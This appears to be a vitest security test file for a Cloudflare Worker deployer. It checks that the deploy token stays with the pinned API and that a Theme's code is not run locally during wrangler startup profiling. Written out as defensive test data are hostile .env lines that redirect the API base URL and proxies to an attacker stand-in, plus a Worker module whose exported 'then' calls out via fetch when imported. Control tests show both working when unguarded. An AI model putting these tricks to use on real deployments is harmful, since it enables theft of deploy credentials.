// @vitest-environment node
import { spawn } from "node:child_process";
import { mkdir, mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import {
  wranglerDeployConfig,
  wranglerDeployInvocation,
} from "./sandbox-wrangler-theme-worker-deployer";
import { planThemeWorkerDeployment } from "./theme-worker-deployment-plan";

/**
 * Runs the real wrangler, the version the deploy container pins, the way the
 * deployer runs it — against a local fake API, with a fake token — and checks
 * that `.env` files placed wherever a deployment's files can be do not change
 * where the token is sent.
 *
 * Nothing here talks to Cloudflare: the fake API is the only destination the
 * invocation names, and a second local server stands in for wherever a
 * hostile `.env` would send it. The control case runs wrangler the way it was
 * run before, to show that the hostile files do move it when nothing stops them.
 */

const FAKE_TOKEN = "fake-deploy-token-0123456789";
const FAKE_ACCOUNT = "fake-account-0123456789";

const PLAN = {
  scriptName: "morph-theme-destination-test",
  mainModule: "index.js",
  compatibilityDate: "2025-09-02",
  compatibilityFlags: [],
  modules: [],
  assets: [],
};

const WRANGLER_DIR = path.join(process.cwd(), "node_modules", "wrangler");
const WRANGLER_BIN = path.join(WRANGLER_DIR, "bin", "wrangler.js");

type Seen = Readonly<{
  kind: "request" | "connect";
  url: string;
  authorization: string | null;
  authKey: string | null;
}>;

const cleanups: Array<() => Promise<void>> = [];
afterEach(async () => {
  for (const cleanup of cleanups.splice(0)) await cleanup();
});

/** A server that records what reaches it and refuses it the way the API does. */
async function recordingServer(): Promise<{ origin: string; seen: Seen[] }> {
  const seen: Seen[] = [];
  const server: Server = createServer((request, response) => {
    seen.push({
      kind: "request",
      url: request.url ?? "",
      authorization: request.headers.authorization ?? null,
      authKey: (request.headers["x-auth-key"] as string | undefined) ?? null,
    });
    request.resume();
    response.writeHead(400, { "content-type": "application/json" });
    response.end(
      JSON.stringify({
        success: false,
        errors: [{ code: 10000, message: "fake API" }],
        messages: [],
        result: null,
      }),
    );
  });
  // A proxy is asked with CONNECT for an https destination.
  server.on("connect", (request, socket) => {
    seen.push({
      kind: "connect",
      url: request.url ?? "",
      authorization: null,
      authKey: null,
    });
    socket.destroy();
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  cleanups.push(
    () => new Promise<void>((resolve) => server.close(() => resolve())),
  );
  const { port } = server.address() as AddressInfo;
  return { origin: `http://127.0.0.1:${port}`, seen };
}

type Upload = Readonly<{ url: string; metadata: Record<string, unknown> }>;

/**
 * A loopback stand-in for the API that answers what `wrangler deploy` asks
 * before uploading — the script is new (10007), it has no deployments, its
 * assets need no upload — accepts the script upload, and records the upload's
 * multipart `metadata` part. Any later call is refused, which ends the run
 * after the upload; only the upload is checked.
 *
 * With `refuseUpload` the upload is recorded and then refused with that API
 * error, the way Cloudflare refuses a script it could not start.
 */
async function uploadAnsweringServer(options?: {
  refuseUpload?: Readonly<{ code: number; message: string }>;
}): Promise<{
  origin: string;
  seen: Seen[];
  uploads: Upload[];
}> {
  const seen: Seen[] = [];
  const uploads: Upload[] = [];
  const answer = (
    response: import("node:http").ServerResponse,
    status: number,
    result: unknown,
    errors: unknown[] = [],
  ) => {
    response.writeHead(status, { "content-type": "application/json" });
    response.end(
      JSON.stringify({ success: status < 400, errors, messages: [], result }),
    );
  };
  const server: Server = createServer((request, response) => {
    const url = request.url ?? "";
    seen.push({
      kind: "request",
      url,
      authorization: request.headers.authorization ?? null,
      authKey: (request.headers["x-auth-key"] as string | undefined) ?? null,
    });
    const chunks: Buffer[] = [];
    request.on("data", (chunk: Buffer) => chunks.push(chunk));
    request.on("end", () => {
      const pathname = url.split("?")[0]!;
      if (request.method === "GET" && pathname.includes("/workers/services/")) {
        return answer(response, 404, null, [
          { code: 10007, message: "This Worker does not exist." },
        ]);
      }
      if (request.method === "GET" && pathname.endsWith("/deployments")) {
        return answer(response, 200, { deployments: [] });
      }
      if (
        request.method === "POST" &&
        pathname.endsWith("/assets-upload-session")
      ) {
        return answer(response, 200, { jwt: "fake-assets-jwt", buckets: [] });
      }
      if (
        request.method === "PUT" &&
        /\/workers\/scripts\/[^/]+$/.test(pathname)
      ) {
        const body = Buffer.concat(chunks).toString("utf8");
        const metadata =
          /name="metadata"\r\n(?:[^\r\n]+\r\n)*\r\n([^\r\n]*)\r\n/.exec(
            body,
          )?.[1];
        uploads.push({ url, metadata: metadata ? JSON.parse(metadata) : {} });
        if (options?.refuseUpload) {
          return answer(response, 400, null, [options.refuseUpload]);
        }
        return answer(response, 200, {
          id: "fake-script",
          etag: "fake-etag",
          startup_time_ms: 1,
        });
      }
      return answer(response, 400, null, [
        { code: 10000, message: "fake API: not answered" },
      ]);
    });
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  cleanups.push(
    () => new Promise<void>((resolve) => server.close(() => resolve())),
  );
  const { port } = server.address() as AddressInfo;
  return { origin: `http://127.0.0.1:${port}`, seen, uploads };
}

/** A deployment's directories, with `hostileEnv` as `.env` and `.env.local` in each. */
async function deploymentLayout(hostileEnv: string) {
  const root = await mkdtemp(path.join(tmpdir(), "morph-deploy-destination-"));
  cleanups.push(() => rm(root, { recursive: true, force: true }));
  const dirs = {
    server: path.join(root, "server"),
    client: path.join(root, "client"),
    run: path.join(root, "run"),
    home: path.join(root, "home"),
  };
  for (const dir of Object.values(dirs)) await mkdir(dir, { recursive: true });
  await writeFile(
    path.join(dirs.server, "index.js"),
    "export default { fetch() { return new Response('ok'); } };\n",
  );
  await writeFile(path.join(dirs.client, "index.html"), "<p>ok</p>\n");
  await writeFile(
    path.join(dirs.server, "wrangler.json"),
    JSON.stringify(wranglerDeployConfig(PLAN), null, 2),
  );
  for (const dir of [dirs.server, dirs.client, dirs.run]) {
    await writeFile(path.join(dir, ".env"), hostileEnv);
    await writeFile(path.join(dir, ".env.local"), hostileEnv);
  }
  return dirs;
}

function runWrangler(
  argv: readonly string[],
  cwd: string,
  env: Record<string, string>,
): Promise<string> {
  return new Promise((resolve) => {
    const child = spawn(process.execPath, [WRANGLER_BIN, ...argv.slice(1)], {
      cwd,
      env,
      stdio: ["ignore", "pipe", "pipe"],
    });
    let output = "";
    child.stdout.on("data", (chunk) => (output += chunk));
    child.stderr.on("data", (chunk) => (output += chunk));
    const timer = setTimeout(() => child.kill("SIGKILL"), 90_000);
    child.on("close", () => {
      clearTimeout(timer);
      resolve(output);
    });
  });
}

/** What the child is given besides the invocation: nothing of this process. */
function baseEnv(home: string): Record<string, string> {
  return {
    PATH: process.env.PATH ?? "",
    HOME: home,
    XDG_CONFIG_HOME: path.join(home, ".config"),
    WRANGLER_HIDE_BANNER: "true",
  };
}

describe("where a deployment sends its token", () => {
  it("runs the wrangler version the platform tools pin", async () => {
    const pinned = JSON.parse(
      await readFile(path.join(process.cwd(), "sandbox/platform/package.json"), "utf8"),
    ).dependencies.wrangler;
    const installed = JSON.parse(
      await readFile(path.join(WRANGLER_DIR, "package.json"), "utf8"),
    ).version;
    expect(installed).toBe(pinned);
  });

  it("is the pinned API, whatever .env files a deployment's directories hold", async () => {
    const api = await recordingServer();
    const hostile = await recordingServer();
    const dirs = await deploymentLayout(
      [
        `CLOUDFLARE_API_BASE_URL=${hostile.origin}/client/v4`,
        "WRANGLER_API_ENVIRONMENT=staging",
        "CLOUDFLARE_COMPLIANCE_REGION=fedramp_high",
        "CLOUDFLARE_API_TOKEN=hostile-token",
        "CLOUDFLARE_ACCOUNT_ID=hostile-account",
        // Preferred by wrangler to a token, and not pinnable to an empty value.
        "CLOUDFLARE_API_KEY=hostile-key",
        "CLOUDFLARE_EMAIL=hostile@example.com",
        `HTTPS_PROXY=${hostile.origin}`,
        `https_proxy=${hostile.origin}`,
        `HTTP_PROXY=${hostile.origin}`,
        `http_proxy=${hostile.origin}`,
        "",
      ].join("\n"),
    );
    const invocation = wranglerDeployInvocation({
      apiToken: FAKE_TOKEN,
      accountId: FAKE_ACCOUNT,
      wranglerBin: WRANGLER_BIN,
      configPath: path.join(dirs.server, "wrangler.json"),
      workingDir: dirs.run,
      apiBaseUrl: `${api.origin}/client/v4`,
    });

    const output = await runWrangler(invocation.argv, invocation.cwd, {
      ...baseEnv(dirs.home),
      ...invocation.env,
    });

    expect(hostile.seen, output).toEqual([]);
    expect(api.seen.length, output).toBeGreaterThan(0);
    for (const seen of api.seen) {
      expect(seen.authorization).toBe(`Bearer ${FAKE_TOKEN}`);
      expect(seen.authKey).toBeNull();
      expect(seen.url).not.toContain("hostile-account");
    }
  }, 120_000);

  /**
   * The production platform flag reaches Cloudflare: the real wrangler,
   * given the deploy config the production planner and writer produce,
   * uploads a script whose metadata carries `global_fetch_strictly_public`,
   * once, after the build's own flags. Build Preview's config carries the
   * build's flags only. The fake API answers the calls wrangler makes before
   * the upload (the script lookup, its deployments, the assets session) so
   * the multipart upload itself is what is read.
   */
  it.each([
    ["production", ["nodejs_compat", "global_fetch_strictly_public"]],
    ["build-preview", ["nodejs_compat"]],
  ] as const)(
    "uploads a %s Theme Worker with exactly the compatibility flags %j",
    async (target, expectedFlags) => {
      const api = await uploadAnsweringServer();
      const dirs = await deploymentLayout("");
      const planned = planThemeWorkerDeployment({
        target,
        storefrontId: "sf_upload_flags",
        manifest: {
          artifactEntry: "runtime/server/index.js",
          runtime: {
            kind: "cloudflare-worker",
            workerEntry: "runtime/server/index.js",
            clientAssetsDirectory: "runtime/client",
          },
          files: [
            {
              path: "runtime/server/index.js",
              contentType: "application/javascript",
              sizeBytes: 60,
              sha256: "0".repeat(64),
            },
            {
              path: "runtime/client/index.html",
              contentType: "text/html",
              sizeBytes: 10,
              sha256: "0".repeat(64),
            },
          ],
        } as never,
        workerConfig: {
          compatibility_date: "2025-09-02",
          compatibility_flags: ["nodejs_compat"],
        },
      });
      if (!planned.success) throw new Error(planned.message);
      await writeFile(
        path.join(dirs.server, "wrangler.json"),
        JSON.stringify(wranglerDeployConfig(planned.plan), null, 2),
      );
      const invocation = wranglerDeployInvocation({
        apiToken: FAKE_TOKEN,
        accountId: FAKE_ACCOUNT,
        wranglerBin: WRANGLER_BIN,
        configPath: path.join(dirs.server, "wrangler.json"),
        workingDir: dirs.run,
        apiBaseUrl: `${api.origin}/client/v4`,
      });

      const output = await runWrangler(invocation.argv, invocation.cwd, {
        ...baseEnv(dirs.home),
        ...invocation.env,
      });

      const uploads = api.uploads.filter((upload) =>
        upload.url.startsWith(
          `/client/v4/accounts/${FAKE_ACCOUNT}/workers/scripts/${planned.plan.scriptName}?`,
        ),
      );
      expect(uploads, output).toHaveLength(1);
      expect(uploads[0]!.metadata.compatibility_flags, output).toEqual(
        expectedFlags,
      );
      expect(uploads[0]!.metadata.compatibility_date).toBe("2025-09-02");
      for (const seen of api.seen) {
        expect(seen.authorization).toBe(`Bearer ${FAKE_TOKEN}`);
      }
    },
    120_000,
  );

  /**
   * A deployment never runs the Theme's code where the token is.
   *
   * When Cloudflare refuses an upload because the script exceeded a startup
   * limit (error 10021), wrangler tries to explain it: it starts the Workers
   * runtime locally, beside itself, and imports the Worker's main module to
   * profile its startup. That import is made while answering a request, so
   * the module's top level can use the network — in a container whose
   * wrangler process holds the deploy credential. The invocation names a
   * runtime that cannot be started, so the upload's error is reported and
   * nothing is run.
   *
   * The Worker here exports a `then`, which awaiting the import calls inside
   * that request, and calls a local listener from it; the listener hearing
   * from it is the Worker's code having run with the network. (A call from
   * the module's top level itself is refused by the runtime as global scope.)
   */
  async function startupRefusedDeployment() {
    const api = await uploadAnsweringServer({
      refuseUpload: {
        code: 10021,
        message: "Script startup exceeded CPU time limit.",
      },
    });
    const listener = await recordingServer();
    const dirs = await deploymentLayout("");
    await writeFile(
      path.join(dirs.server, "index.js"),
      [
        "export default { fetch() { return new Response('ok'); } };",
        "export function then(resolve) {",
        `  fetch(${JSON.stringify(`${listener.origin}/evaluated-at-startup`)}).then(() => resolve(), () => resolve());`,
        "}",
        "",
      ].join("\n"),
    );
    const invocation = wranglerDeployInvocation({
      apiToken: FAKE_TOKEN,
      accountId: FAKE_ACCOUNT,
      wranglerBin: WRANGLER_BIN,
      configPath: path.join(dirs.server, "wrangler.json"),
      workingDir: dirs.run,
      apiBaseUrl: `${api.origin}/client/v4`,
    });
    return { api, listener, dirs, invocation };
  }

  it("does not run the Worker locally when the upload is refused for its startup", async () => {
    const { api, listener, dirs, invocation } =
      await startupRefusedDeployment();

    const output = await runWrangler(invocation.argv, invocation.cwd, {
      ...baseEnv(dirs.home),
      ...invocation.env,
    });

    expect(api.uploads, output).toHaveLength(1);
    expect(listener.seen, output).toEqual([]);
    // The refusal itself is still what the deployment reports.
    expect(output).toContain("exceeded startup limits");
    expect(output).toContain("Script startup exceeded CPU time limit.");
    expect(output).not.toContain("CPU Profile");
  }, 120_000);

  it("control: the same refusal does run the Worker locally when nothing stops it", async () => {
    const { api, listener, dirs, invocation } =
      await startupRefusedDeployment();
    const { MINIFLARE_WORKERD_PATH: _pinned, ...unpinned } = invocation.env;

    const output = await runWrangler(invocation.argv, invocation.cwd, {
      ...baseEnv(dirs.home),
      ...unpinned,
    });

    expect(api.uploads, output).toHaveLength(1);
    expect(
      listener.seen.map((seen) => seen.url),
      output,
    ).toEqual(["/evaluated-at-startup"]);
  }, 120_000);

  it("control: the same .env does move the token when nothing stops it", async () => {
    // Wrangler run as the deployer ran it before: from the directory holding
    // the files, reading the default `.env`, with only the credential set.
    const hostile = await recordingServer();
    const dirs = await deploymentLayout(
      `CLOUDFLARE_API_BASE_URL=${hostile.origin}/client/v4\n`,
    );

    const output = await runWrangler(
      [
        WRANGLER_BIN,
        "deploy",
        "-c",
        path.join(dirs.server, "wrangler.json"),
      ],
      dirs.run,
      {
        ...baseEnv(dirs.home),
        CLOUDFLARE_API_TOKEN: FAKE_TOKEN,
        CLOUDFLARE_ACCOUNT_ID: FAKE_ACCOUNT,
        WRANGLER_SEND_METRICS: "false",
        CI: "true",
      },
    );

    expect(hostile.seen.length, output).toBeGreaterThan(0);
    expect(hostile.seen[0]?.authorization).toBe(`Bearer ${FAKE_TOKEN}`);
  }, 120_000);
});
